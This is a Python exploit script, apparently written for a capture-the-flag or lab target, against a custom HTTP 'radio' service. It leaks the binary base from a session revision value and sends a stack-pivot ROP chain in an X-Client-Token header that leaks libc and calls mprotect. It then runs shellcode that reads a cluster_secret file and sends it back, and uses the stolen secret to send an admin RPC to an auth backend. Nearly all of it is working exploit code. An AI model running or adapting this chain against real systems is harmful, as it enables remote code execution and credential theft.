#!/usr/bin/env python3
"""v2 in-process exploit, worker-safe.

Front now runs as master + N single-threaded workers (SO_REUSEPORT). The
session cache is per-worker, so register+login+trigger must share one TCP
connection (one worker). The ROP chain also stages the shellcode robustly:
it never blocks on a "wrong" fd (asio sockets are non-blocking), it reads on
every candidate fd twice with a poll(0,0,T) pause in between, so the correct
fd is caught without hanging a worker.
"""
import os, socket, struct, sys, time, json
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import front_inprocess as radio
except Exception:
    import radio
from pwn import context, ELF, p64

context.log_level = "error"; context.arch = "amd64"
_libc_obj = None


def _libc():
    global _libc_obj
    if _libc_obj is None:
        _libc_obj = ELF(os.environ.get("V2_LIBC") or radio.ensure_libc(2), checksec=False)
    return _libc_obj

OFF_DEFAULT_ACTIVE = 0xa1390
REV_MASK           = 0x9E3779B97F4A7C15
PIVOT_RSI          = 0x77ee0   # lea 0x70(%rsi), %rsp ; ret
POP_RDI_RBP        = 0x7c5c3
POP_RSI            = 0x792d7
POP_RDX            = 0x16ce42  # pop rdx ; ret
POP_RAX            = 0x11295b
MOV_RDX_RAX        = 0x78c32
EDX_0x10           = 0xab247
PLT_WRITE          = 0x6C230
PLT_READ           = 0x6CB10
PLT_PAUSE          = 0x6C010   # -> mprotect after GOT overwrite
PLT_POLL           = 0x6CBA0
PLT_FCNTL          = 0x6C3C0
PLT_SIGNAL         = 0x6C8F0  # signal(13, SIG_IGN) so broken-pipe writes don't kill us
GOT_WRITE          = 0x449148
GOT_PAUSE          = 0x449038
SHELL_ADDR         = 0x44e000
MPROTECT_PAGE      = 0x44e000

# shellcode: locate our client fd by peeking for the 0xAB handshake magic.
_src = radio.SC_SOURCE
_i = _src.index("    /* r15 = our client socket")
_j = _src.index("outer:")
_prologue = r"""
findretry:
    mov r15, 48
findloop:
    mov eax, 45
    mov edi, r15d
    lea rsi, [rsp-0x300]
    mov edx, 1
    mov r10d, 0x42
    xor r8d, r8d
    xor r9d, r9d
    syscall
    cmp rax, 1
    jne findnext
    cmp byte ptr [rsp-0x300], 0xAB
    je found
findnext:
    dec r15
    cmp r15, 3
    jge findloop
    mov eax, 35
    lea rdi, [rip+delayts]
    xor esi, esi
    syscall
    jmp findretry
found:
    xor eax, eax
    mov edi, r15d
    lea rsi, [rsp-0x300]
    mov edx, 1
    syscall
    /* ---- exfiltrate cluster_secret to the client (r15) ---- */
    lea rdi, [rip+exfil_buf]
    cld
    xor eax, eax
    mov ecx, 8
    rep stosq
    mov eax, 2
    lea rdi, [rip+secret_path]
    xor esi, esi
    xor edx, edx
    syscall
    test rax, rax
    js no_secret
    mov r12, rax
    xor eax, eax
    mov edi, r12d
    lea rsi, [rip+exfil_buf]
    mov edx, 64
    syscall
    mov r14, rax
    mov eax, 3
    mov edi, r12d
    syscall
no_secret:
    mov eax, 1
    mov edi, r15d
    lea rsi, [rip+exfil_buf]
    mov edx, 64
    syscall
"""
SC2 = __import__("pwn").asm(_src[:_i] + _prologue + _src[_j:]
                            + "\ndelayts: .quad 0\n.quad 1000000\n")
MAGIC = 0xAB
FDS = range(3, 14)


def _recvn(s, n, t=8):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            break
        b += c
    return b


class V2:
    def __init__(self, host=None, port=None):
        self.host = host or os.environ.get("RADIO_HOST", "127.0.0.1")
        self.port = int(port or os.environ.get("RADIO_PORT", "8080"))

    # ---- minimal HTTP over one socket ------------------------------------
    def _read_response(self, s):
        buf = b""
        while b"\r\n\r\n" not in buf:
            c = s.recv(1)
            if not c:
                return b"", {}
            buf += c
        head, _, body = buf.partition(b"\r\n\r\n")
        hdrs = {}
        for line in head.split(b"\r\n")[1:]:
            if b":" in line:
                k, v = line.split(b":", 1)
                hdrs[k.strip().lower()] = v.strip()
        clen = int(hdrs.get(b"content-length", b"0") or b"0")
        while len(body) < clen:
            c = s.recv(clen - len(body))
            if not c:
                break
            body += c
        return body, hdrs

    def _send(self, s, path, body, cookie=None):
        req = b"POST " + path.encode() + b" HTTP/1.1\r\nHost: x\r\n" \
              b"Content-Type: application/json\r\n"
        if cookie:
            req += b"Cookie: " + cookie + b"\r\n"
        req += b"Content-Length: %d\r\nConnection: keep-alive\r\n\r\n" % len(body)
        s.sendall(req + body)
        return self._read_response(s)

    # ---- ROP helpers ------------------------------------------------------
    def _set_rdx(self, E, v):
        return p64(E + POP_RDX) + p64(v)

    def _read_stage(self, E, dst, ln, wait=500):
        # wait long enough for the attacker's payload, then one non-blocking
        # pass over all candidate fds (they were made O_NONBLOCK above).
        c = p64(E + POP_RDI_RBP) + p64(0) + p64(0)
        c += p64(E + POP_RSI) + p64(0)
        c += self._set_rdx(E, wait)
        c += p64(E + PLT_POLL)
        for fd in FDS:
            c += p64(E + POP_RDI_RBP) + p64(fd) + p64(0)
            c += p64(E + POP_RSI) + p64(E + dst)
            c += self._set_rdx(E, ln)
            c += p64(E + PLT_READ)
        return c

    def _nonblock(self, E):
        # fcntl(fd, F_SETFL, O_NONBLOCK) on every candidate fd so the read
        # sweep never blocks on an asio reactor fd (eventfd/epoll/timerfd);
        # their numbers differ under the prefork-per-connection model.
        c = b""
        for fd in FDS:
            c += p64(E + POP_RDI_RBP) + p64(fd) + p64(0)
            c += p64(E + POP_RSI) + p64(4)          # F_SETFL
            c += self._set_rdx(E, 0x800)            # O_NONBLOCK
            c += p64(E + PLT_FCNTL)
        return c

    def _chain(self, E, shell_len):
        c = b""
        # 0. ignore SIGPIPE: fd-sweep writes to broken pipes must not kill us
        c += p64(E + POP_RDI_RBP) + p64(13) + p64(0)
        c += p64(E + POP_RSI) + p64(1)          # SIG_IGN
        c += p64(E + PLT_SIGNAL)
        # 0b. make candidate fds non-blocking so the read sweep can't hang
        c += self._nonblock(E)
        # 1. leak write@got on every candidate fd (writes never block)
        for fd in FDS:
            c += p64(E + POP_RDI_RBP) + p64(fd) + p64(0)
            c += p64(E + POP_RSI) + p64(E + GOT_WRITE)
            c += self._set_rdx(E, 8)
            c += p64(E + PLT_WRITE)
        # 2. read mprotect addr into pause@got (exactly 8 bytes, so we don't
        #    swallow the head of the shellcode that may already be buffered)
        c += self._read_stage(E, GOT_PAUSE, 8)
        # 3. mprotect(page,0x1000,7) via pause@plt
        c += p64(E + POP_RDI_RBP) + p64(E + MPROTECT_PAGE) + p64(0)
        c += p64(E + POP_RSI) + p64(0x1000)
        c += self._set_rdx(E, 7)
        c += p64(E + PLT_PAUSE)
        # 4. read shellcode, then jump
        c += self._read_stage(E, SHELL_ADDR, shell_len)
        c += p64(E + SHELL_ADDR)
        return c

    def run(self, shellcode):
        s = socket.create_connection((self.host, self.port), timeout=10)
        u = b"u%d%d" % (int(time.time() * 1000) % 10**6, os.getpid() % 1000)
        self._send(s, "/register", (b'{"username":"' + u + b'","password":"p"}'))
        body, hdrs = self._send(s, "/login", (b'{"username":"' + u + b'","password":"p"}'))
        tok = b""
        sc = hdrs.get(b"set-cookie", b"")
        if sc.startswith(b"session="):
            tok = sc[len(b"session="):].split(b";")[0]
        rev = json.loads(body.decode())["revision"]
        E = (rev ^ REV_MASK) - OFF_DEFAULT_ACTIVE; self.base = E
        blob = b"\x00" * 104 + p64(E + PIVOT_RSI) + self._chain(E, len(shellcode))
        req = (b"GET /playlists HTTP/1.1\r\nHost: x\r\nCookie: session=" + tok +
               b"\r\nX-Client-Token: %d:%s\r\nConnection: keep-alive\r\n\r\n"
               % (len(blob), blob.hex().encode()))
        s.sendall(req)
        leak = _recvn(s, 8)
        if len(leak) < 8:
            raise RuntimeError("leak failed (%d)" % len(leak))
        self.libc = struct.unpack("<Q", leak[:8])[0] - _libc().symbols["write"]
        s.sendall(p64(self.libc + _libc().symbols["mprotect"]))
        time.sleep(0.4)
        s.sendall(shellcode)
        # magic byte lets the shellcode find our fd, then it exfiltrates the
        # victim's cluster_secret (64 bytes).
        s.sendall(b"\xab")
        self.secret = _recvn(s, 64).strip()
        return s


if __name__ == "__main__":
    import subprocess, glob
    v = V2()
    t = v.run(SC2)
    print("shellcode armed, libc", hex(v.libc))
    print("stolen cluster_secret:", v.secret.decode(errors="replace"))
    ip = radio.auth_ip(radio.find_auth(2))
    t.settimeout(6); t.sendall(socket.inet_aton(ip) + struct.pack("!H", 9001))
    print("connect status", _recvn(t, 1))
    t.sendall(radio.rpc_frame(v.secret, 1, 5, b"admin" + b"\x00" * 27, rid=1))
    hdr = _recvn(t, 56); plen = struct.unpack("<I", hdr[12:16])[0]
    print("LOOKUP resp", (_recvn(t, plen) if plen else b"").hex())
